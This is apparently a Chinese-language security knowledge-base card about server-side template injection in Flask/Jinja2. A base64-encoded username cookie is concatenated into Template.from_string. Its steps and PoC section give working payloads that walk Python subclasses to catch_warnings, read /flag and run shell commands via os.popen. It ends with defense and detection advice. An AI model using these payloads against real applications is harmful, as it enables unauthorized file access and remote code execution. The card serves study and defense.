---
id: web-python-ssti-jinja2-from-string-base64-cookie-concat-rce
title: Jinja2 Template.from_string 直接编译拼接后的用户输入：base64 Cookie 中的 username 触发 SSTI RCE
type: scenario
domain: web
path: web/python/ssti
technique: jinja2-from-string-concat-cookie-ssti
tags:
- python
- flask
- jinja2
- ssti
- cookie
- base64
- rce
- from-string
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1260
  verified_at: '2026-12-14T16:27:24+08:00'
  notes: 已对照原文核对：from_string 拼接 base64 Cookie 触发 SSTI、catch_warnings 链与原文一致；已把读文件路径修正为 /flag；原文未标注受影响版本。
url: /docs/web/python/ssti/web-python-ssti-jinja2-from-string-base64-cookie-concat-rce/
draft: false
kb_aliases:
- Template.from_string SSTI
- from_string 模板注入
- Cookie username SSTI
- base64 Cookie 模板注入
- catch_warnings 链
- Jinja2 源码拼接
---

## 一句话结论

应用把 Cookie 中 base64 解码的 username 直接拼接进 `Jinja2.from_string("Hello , " + username + '!')` 并渲染，用户输入被当作模板源码编译；在 Cookie 里放入 `{% ... %}` 表达式即可执行 Jinja2 模板代码，经 `[] .__class__.__base__.__subclasses__()` 按类名匹配到 `catch_warnings`，再用其 `__init__.__globals__['__builtins__']` 读文件或执行命令。

## 原理

- **`from_string` 的入参就是模板源码**：`Template.from_string(source)`（常被 `from jinja2 import Template as Jinja2` 后写成 `Jinja2.from_string`）与 `render_template_string` 一样，把字符串编译成模板并渲染；字符串拼接不会改变模板语法边界，用户输入中的 `{% %}`、`{{ }}` 会被解析执行。
- **与 `render_template` 的本质区别**：`render_template` 加载磁盘上的固定模板文件，用户输入只能作为模板变量（且默认 HTML 转义），不能变成模板语法；而 `from_string` 把用户输入当源码，等价于把模板编译器暴露给攻击者。
- **Python 3 子类遍历链**：`[]` 是 list 实例，`[].__class__.__base__` 得到 `object`；`object.__subclasses__()` 枚举当前解释器已加载的类。用 `{% if c.__name__ == 'catch_warnings' %}` 按类名匹配，避免硬编码索引随环境变化；`catch_warnings.__init__.__globals__` 是 warnings 模块的全局命名空间，`['__builtins__']` 提供 `open`/`eval` 等内建。
- **读文件与命令执行两条出口**：读 flag 用 `__builtins__.open('/flag','r').read()`；命令执行用 `__builtins__.eval("__import__('os').popen('whoami').read()")`，或从 `__globals__` 里直接取 os。
- **base64 只是传输层**：服务端 `str(base64.b64decode(cookie), 'utf-8')` 还原模板源码；base64 让 payload 可以安全放进 Cookie，并规避对原始字符的简单拦截。

## 触发条件

- 用户可控字符串被直接作为 Jinja2 模板源码交给 `Template.from_string`/`Environment.from_string`/`render_template_string`，或被拼接进模板源码字符串；
- 使用普通 `Environment`（默认无沙箱），或沙箱存在可绕过的属性访问（见沙箱逃逸卡）；
- 输入通道可达（本例为 base64 Cookie，其他如 URL 参数、请求头、上传文件名同理）。

## 利用步骤

1. 确认模板求值：Cookie 的 username 放 base64(`{{7*7}}`)，响应出现 49。
2. 读 flag：放入 base64 编码的
   `{% for c in [].__class__.__base__.__subclasses__() %}{% if c.__name__=='catch_warnings' %}{{ c.__init__.__globals__['__builtins__'].open('/flag', 'r').read() }}{% endif %}{% endfor %}`
3. 执行命令：把 `open(...).read()` 换成
   `c.__init__.__globals__['__builtins__'].eval("__import__('os').popen('whoami').read()")`。
4. 将整个 payload base64 后写入 `username` Cookie，发起任意会渲染该模板的请求。

## PoC

```text
# 读文件（base64 后放入 Cookie: username=...）
{% for c in [].__class__.__base__.__subclasses__() %}{% if c.__name__=='catch_warnings' %}{{ c.__init__.__globals__['__builtins__'].open('/flag', 'r').read() }}{% endif %}{% endfor %}

# 执行命令
{% for c in [].__class__.__base__.__subclasses__() %}{% if c.__name__=='catch_warnings' %}{{c.__init__.__globals__['__builtins__'].eval("__import__('os').popen('whoami').read()") }}{% endif %}{% endfor %}
```

## 变体与关联

- `render_template_string` 类 sink 与 WAF 黑名单驱动 payload（见 [[web-python-ssti-flask-source-read-waf-blacklist-driven-payload]]、[[web-python-ssti-zip-filename-render-template-string-octal-escape]]）。
- 子类索引枚举与 `_wrap_close` 替代链（见 [[web-python-ssti-jinja2-subclasses-index-rce]]、[[web-python-ssti-jinja2-subclass-loop-name-match-no-index]]）。
- 沙箱场景下的属性访问绕过（见 [[web-python-ssti-jinja2-attr-filter-format-sandbox-escape]]）。
- pickle 反序列化后再渲染模板的组合链（见 [[web-python-deserialization-pickle-reduce-render-template-ssti]]）。

## 检测与防御

- 不要把用户输入当模板源码：用 `render_template` 固定模板 + 变量传参（默认转义），或预编译模板白名单。
- 必须动态模板时使用 `SandboxedEnvironment` 并限制可用过滤器/全局对象，且及时升级 Jinja2。
- 检测：Cookie/参数 base64 解码后含 `{{`、`{%`、`__class__`、`__subclasses__`、`catch_warnings`、`__globals__` 等特征；模板渲染接口响应出现类名/文件内容。
- 审计 `from_string`、`render_template_string`、`Template(`、`Environment(` 的用户输入来源。
